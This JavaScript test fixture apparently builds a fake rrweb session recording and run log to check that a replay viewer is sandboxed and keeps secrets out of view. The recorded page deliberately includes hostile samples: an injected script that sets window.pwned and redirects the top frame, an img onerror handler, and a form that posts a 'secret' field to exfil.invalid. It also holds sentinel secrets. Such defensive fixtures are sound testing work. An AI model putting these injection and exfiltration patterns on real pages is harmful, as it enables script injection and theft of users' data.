import { mkdir, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { createHash } from "node:crypto";
import { gzipSync } from "node:zlib";

/** Local fake data only. Shared by the reader contract and browser verification. */
/**
 * `extras.selfUpdate` adds a DOM update the page makes on its own while the agent waits.
 * `extras.typing` adds three typed actions: plain text the recording shows, a password field with
 * a plain name that rrweb recorded as asterisks, and keys sent without a known target.
 */
export async function runFixture(root, id = "checkout", failureView = "web", extras = {}) {
  const directory = join(root, "runs", id),
    stage = join(directory, "stage");
  await mkdir(join(stage, "views/web"), { recursive: true });
  await mkdir(join(stage, "assets"), { recursive: true });
  const hash = (bytes) => createHash("sha256").update(bytes).digest("hex");
  const css = Buffer.from(
    "body{margin:0;padding:40px;background:#f4f5f7;color:#20242a;font-family:system-ui}h1{font-size:32px}#state{padding:24px;border:1px solid #aaa;background:white;border-radius:12px}#state[data-state=open]{animation:enter 180ms both}h1{animation:headline 1s both}@keyframes headline{from{opacity:0.001}}@keyframes enter{from{opacity:0}to{opacity:1}}"
  );
  const digest = hash(css);
  await writeFile(join(stage, "assets", digest), css);
  await writeFile(
    join(stage, "assets/index.json"),
    JSON.stringify({
      "https://fixture.invalid/app.css": { hash: digest, mime: "text/css", bytes: css.length },
    })
  );
  const text = (id, textContent) => ({ id, type: 3, textContent });
  const element = (id, tagName, attributes = {}, childNodes = []) => ({
    id,
    type: 2,
    tagName,
    attributes,
    childNodes,
  });
  const records = [
    {
      type: 4,
      timestamp: 100000,
      data: { href: "https://fixture.invalid/checkout", width: 1000, height: 560 },
    },
    {
      type: 2,
      timestamp: 100010,
      data: {
        initialOffset: { top: 0, left: 0 },
        node: {
          type: 0,
          id: 1,
          childNodes: [
            element(2, "html", {}, [
              element(3, "head", {}, [
                element(4, "link", { rel: "stylesheet", href: "https://fixture.invalid/app.css" }),
              ]),
              element(5, "body", {}, [
                element(6, "h1", {}, [text(7, "Synthetic workshop")]),
                element(8, "p", {}, [text(9, "Review your order")]),
                element(10, "div", { id: "state", "data-state": "open" }, [
                  text(11, "Ready for checkout"),
                ]),
                element(12, "script", {}, [
                  text(13, 'window.pwned=true;top.location="https://escape.invalid"'),
                ]),
                element(14, "img", {
                  alt: "",
                  src: "https://exfil.invalid/private",
                  onerror: "window.pwned=true",
                }),
                element(15, "form", { action: "https://exfil.invalid/form", method: "POST" }, [
                  element(16, "input", {
                    name: "secret",
                    value: "FAKE_SENTINEL",
                    "aria-label": "Test value",
                  }),
                  element(17, "button", { type: "submit" }, [text(18, "Submit")]),
                ]),
                element(19, "a", { href: "https://escape.invalid", target: "_top" }, [
                  text(20, "Escape"),
                ]),
              ]),
            ]),
          ],
        },
      },
    },
    {
      type: 3,
      timestamp: 110000,
      data: { source: 1, positions: [{ x: 250, y: 200, id: 10, timeOffset: 0 }] },
    },
    {
      type: 3,
      timestamp: 131000,
      data: {
        source: 0,
        texts: [{ id: 11, value: "Checkout unavailable" }],
        attributes: [],
        removes: [],
        adds: [],
      },
    },
    {
      type: 3,
      timestamp: 138000,
      data: { source: 4, width: 390, height: 844 },
    },
    {
      type: 3,
      timestamp: 139000,
      data: {
        source: 0,
        texts: [{ id: 11, value: "Later page state" }],
        attributes: [],
        removes: [],
        adds: [],
      },
    },
  ];
  const mutation = (timestamp, value) => ({
    type: 3,
    timestamp,
    data: { source: 0, texts: [{ id: 9, value }], attributes: [], removes: [], adds: [] },
  });
  if (extras.selfUpdate) records.push(mutation(118000, "Still checking stock"));
  if (extras.typing)
    records.push(
      // Input can land well before the logged start: evidence capture adds to the logged time.
      { type: 3, timestamp: 105100, data: { source: 5, id: 16, text: "Ada", isChecked: false } },
      { type: 3, timestamp: 107050, data: { source: 5, id: 16, text: "******", isChecked: false } }
    );
  records.sort((a, b) => a.timestamp - b.timestamp);
  const rows = records.map((event, i) => ({
    seq: i + 1,
    t: event.timestamp - 100000,
    view: "web",
    event,
  }));
  const index = {
    schemaVersion: 1,
    view: "web",
    calibrations: [{ document: "doc", seq: 1, browserTime: 100000, t: 0 }],
    checkpoints: [
      {
        meta: { block: "000001.ndjson.gz", seq: 1 },
        snapshot: { block: "000001.ndjson.gz", seq: 2 },
      },
    ],
    blocks: [],
  };
  for (const [i, entries] of [rows.slice(0, 2), rows.slice(2)].entries()) {
    const raw = Buffer.from(entries.map((row) => JSON.stringify(row)).join("\n") + "\n"),
      bytes = gzipSync(raw),
      path = `00000${i + 1}.ndjson.gz`;
    await writeFile(join(stage, "views/web", path), bytes);
    index.blocks.push({
      path,
      bytes: bytes.length,
      rawBytes: raw.length,
      sha256: hash(bytes),
      seq: { first: entries[0].seq, last: entries.at(-1).seq },
      t: { first: entries[0].t, last: entries.at(-1).t },
      timestamp: { first: entries[0].event.timestamp, last: entries.at(-1).event.timestamp },
      checkpoint: index.checkpoints[0],
    });
  }
  await writeFile(join(stage, "views/web/index.json"), JSON.stringify(index));
  await writeFile(
    join(stage, "manifest.json"),
    JSON.stringify({
      schemaVersion: 1,
      format: "rrweb",
      recorder: { name: "@rrweb/record", version: "2.1.7" },
      player: { name: "@rrweb/replay", version: "2.1.7" },
      assets: "assets/index.json",
      views: [
        {
          view: "web",
          index: "views/web/index.json",
          browser: "chromium",
          viewport: { width: 1000, height: 560 },
          segments: [{ document: "doc", firstSeq: 1, lastSeq: rows.length, missing: [] }],
        },
      ],
      warnings: [],
    })
  );
  const anchor = {
    kind: "record_started",
    by: "conductor",
    t: 0,
    seq: 1,
    format: "rrweb",
    view: "web",
    index: "views/web/index.json",
  };
  await writeFile(join(stage, "events.ndjson"), JSON.stringify(anchor) + "\n");
  const events = [
    {
      kind: "run_phase",
      by: "conductor",
      t: 0,
      phase: "queued",
      runtime: "codex",
      modelAccess: "login",
    },
    anchor,
    { kind: "step_started", by: "conductor", t: 1000, actor: "visitor", step: "checkout" },
    {
      kind: "agent_text",
      by: "agent",
      t: 2000,
      actor: "visitor",
      step: "checkout",
      text: "Check the order confirmation.",
    },
    {
      kind: "action",
      by: "agent",
      actor: "visitor",
      step: "checkout",
      view: "web",
      t: 4000,
      tool: "web_click",
      args: { private: "ACTION_SENTINEL" },
      target: { layer: "semantic", name: "Reserve" },
      ok: true,
      ms: 250,
    },
    ...(extras.typing
      ? [6000, 7000, 8000].map((t, i) => ({
          kind: "action",
          by: "agent",
          actor: "visitor",
          step: "checkout",
          view: "web",
          t,
          tool: i === 2 ? "screen_type" : "web_fill",
          args: i === 2 ? { text: "hunter2" } : { ref: "e1", value: i ? "482913" : "Ada" },
          ...(i < 2 && {
            target: { layer: "semantic", role: "textbox", name: i ? "Code" : "Name" },
          }),
          ok: true,
          ms: 100,
        }))
      : []),
    {
      kind: "console",
      by: "system",
      t: 31000,
      view: "web",
      step: "checkout",
      level: "error",
      text: "Checkout unavailable",
    },
    {
      kind: "expect_result",
      by: "conductor",
      t: 31100,
      actor: "visitor",
      step: "checkout",
      condition: {
        type: "web.visible",
        ...(failureView ? { view: failureView } : {}),
        text: "Order confirmed",
      },
      result: { passed: false, evidence: {}, reason: "Order confirmation missing" },
    },
    {
      kind: "step_finished",
      by: "conductor",
      t: 31125,
      actor: "visitor",
      step: "checkout",
      status: "failed",
      reason: "Order confirmation missing",
    },
    { kind: "step_started", by: "conductor", t: 32000, actor: "visitor", step: "inspect" },
    {
      kind: "run_finished",
      by: "conductor",
      t: 42000,
      verdict: "failed",
      reason: "Order confirmation missing",
    },
  ].map((e, i) => ({ ...e, seq: i + 1 }));
  const log = events.map((e) => JSON.stringify(e)).join("\n") + "\n";
  await writeFile(join(directory, "events.ndjson"), log + "UNCOMMITTED_SENTINEL");
  await writeFile(
    join(directory, "run.json"),
    JSON.stringify({
      run: {
        id,
        flow: "Checkout confirmation",
        startedAt: 1792978200000,
        metadata: { executionSnapshot: { secret: "SNAPSHOT_SENTINEL" } },
      },
      eventIndex: {
        bytes: Buffer.byteLength(log),
        count: events.length,
        lastSeq: events.length,
        lastT: 42000,
      },
      result: {
        verdict: "failed",
        finishedAt: 1792978242000,
        reason: "Order confirmation missing",
      },
    })
  );
  await writeFile(
    join(directory, "report.html"),
    "<!doctype html><title>Fixture report</title><p>Checkout confirmation</p>"
  );
  return { directory, stage, index, digest };
}
